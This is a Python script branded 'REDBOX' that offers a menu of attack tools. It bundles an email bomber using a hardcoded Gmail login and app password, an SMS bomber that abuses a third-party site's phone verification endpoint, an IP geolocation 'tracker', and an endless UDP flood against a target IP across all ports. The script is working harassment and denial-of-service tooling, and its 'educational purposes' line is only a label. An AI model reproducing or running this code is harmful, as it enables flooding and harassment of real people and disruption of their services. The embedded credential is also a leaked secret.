import requests
import sys
import os
import time
os.system("clear")
print("\n\n")
cd=" 		\033[1;31msystem loading........"
for d in cd:
	sys.stdout.write(d)
	sys.stdout.flush()
	time.sleep(0.2)
print("\n\n")
time.sleep(2)
os.system("clear")
print("""\033[1;31m
____         __  __ _____ _____  
  / ____|  /\\   |  \\/  |_   _|  __ \\ 
 | (___   /  \\  | \\  / | | | | |__) |
  \\___ \\ / /\\ \\ | |\\/| | | | |  _  / 
  ____) / ____ \\| |  | |_| |_| | \\ \\ 
 |_____/_/    \\_\\_|  |_|_____|_|  \\_\\

-----------------------+--------------
Owner :SAMIR STLP-REDBOX
Github :https://github.com/DARK-6792M
Facebook:STLP - TEAM
Use only For Educationl purposes.
-----------------------------------
       ----------
       [ REDBOX ]
       ----------
\033[0m""")
usr=input("\033[0;34mEnter your user name :")
psr=input("Enter your password  :")
if usr=="RED-BOX"and psr=="6792":
	print("login succesfully\033[0;32m")
	
else:
	print("password wrong")
	sys.exit()
	
print("""\033[0;31m
welcome to redbox
[1]:Email Bomber
[2]:sms Bomber
[3]:Location Tracker
[4]:DDOS Attrack

""")
menu=input("Enter your choice :")
def a():
	
	import smtplib
	server= smtplib.SMTP("smtp.gmail.com","587")
	server.ehlo()
	server.starttls()
	server.login("redbox6792@gmail.com","vstz ddti nzwq bftr")
	to=input("Enter Target Email:")
	limit=int(input("Enter limit:"))
	msg=input("Write Your Messege here:")
	for i in range(limit):
			
			
			server.sendmail("redbox6792@gmail.com",to,msg)
			print(f"{i}.Email Send Seccesfully")
									
if menu=="1":
	a()
	
	
def b():
	
	
	ip=input("\033[1;34mEnter Target ip: ")
	req=requests.get("http://ip-api.com/json/"+ip)
	
	#print(req.json())
	
	txt=req.json()
	print(f'country:{txt["country"]}')
	print(f'Countrycode:{txt["countryCode"]}')
	print(f'RegionName:{txt["regionName"]}')
	print(f'City:{txt["city"]}')
	print(f'Zipcode:{txt["zip"]}')
	print(f'TimeZone:{txt["timezone"]}')
	print(f'latitiut:{txt["lat"]}')
	print(f'Lontitiut:{txt["lon"]}')
	print(f'Internet provider:{txt["isp"]}')
	print(f'Ip:{txt["query"]}')
	print(f"\033[1;32mLive Location: https//www.google.com/maps/search?api=1&query={txt['lat']},{txt['lon']}\033[1;38m")
	print("Succesfully Track")
		
		
if menu=="3":
	b()
	
def c():
	
	
	import socket, random
	sock=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
	byte_data=random._urandom(1590)
	ip=input("Enter your Target Ip:")
	
	sent=0
	port=0
	while True:
		port+=1
		sock.sendto(byte_data,(ip,port))
		sent+=1
		print(f"sent{sent} packet in {ip} through port {port}")
		if port==65535:
			port=0
			
if menu=="4":
	c()
	

def d():
	
	num = input("\tEnter target number : ")
	am = int(input("\tEnter Ammount : "))
	
	
	sent =0
	
	while sent<am:
	    b = requests.get('https://bikroy.com/data/phone_number_login/verifications/phone_login?phone='+num)
	   
	    if b.status_code == 200:
	        sent+=1
	        print(f"\n\033[1;36m{sent} sms.sent successfully  ")
	    else:
	        pass
	        
if menu=="2":
	d()
	